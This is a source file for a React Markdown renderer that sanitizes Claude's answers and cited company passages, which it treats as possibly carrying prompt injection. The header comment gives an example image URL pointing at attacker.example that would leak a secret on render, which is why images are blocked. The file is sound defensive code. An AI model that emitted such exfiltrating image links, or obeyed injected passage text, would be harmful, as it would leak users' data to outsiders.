// Renders untrusted Markdown: Claude's answers and the source passages it cites.
// Passages are company documents that may contain prompt-injection text, and an
// answer can be steered by them, so neither is trusted:
//
// - Raw HTML is never parsed (no rehype-raw); it shows as literal text.
// - rehype-sanitize then allows only the elements and attributes in SCHEMA. Images
//   are not allowed: a URL like ![](https://attacker.example/?q=secret) would send
//   data out the moment it renders, with no click.
// - Links keep only http, https, and mailto URLs, and open without a referrer or
//   access to this page.

import ReactMarkdown, { type Components } from "react-markdown";
import rehypeSanitize, { defaultSchema, type Options as SanitizeSchema } from "rehype-sanitize";
import remarkGfm from "remark-gfm";

const BLOCKED_TAGS = new Set(["img", "input"]);

export const SCHEMA: SanitizeSchema = {
  ...defaultSchema,
  tagNames: (defaultSchema.tagNames ?? []).filter((tag) => !BLOCKED_TAGS.has(tag)),
  protocols: { href: ["http", "https", "mailto"] },
};

// Elements that fit inside a sentence. Inline mode keeps only these (their text is
// kept when a block element is dropped), for claims rendered inside a line.
const INLINE_ELEMENTS = ["a", "strong", "em", "del", "code", "br"];

const components: Components = {
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  ),
};

export default function Markdown({ text, inline = false }: { text: string; inline?: boolean }) {
  const markdown = (
    <ReactMarkdown
      remarkPlugins={[remarkGfm]}
      rehypePlugins={[[rehypeSanitize, SCHEMA]]}
      components={components}
      {...(inline ? { allowedElements: INLINE_ELEMENTS, unwrapDisallowed: true } : {})}
    >
      {text}
    </ReactMarkdown>
  );
  return inline ? <span className="md">{markdown}</span> : <div className="md">{markdown}</div>;
}
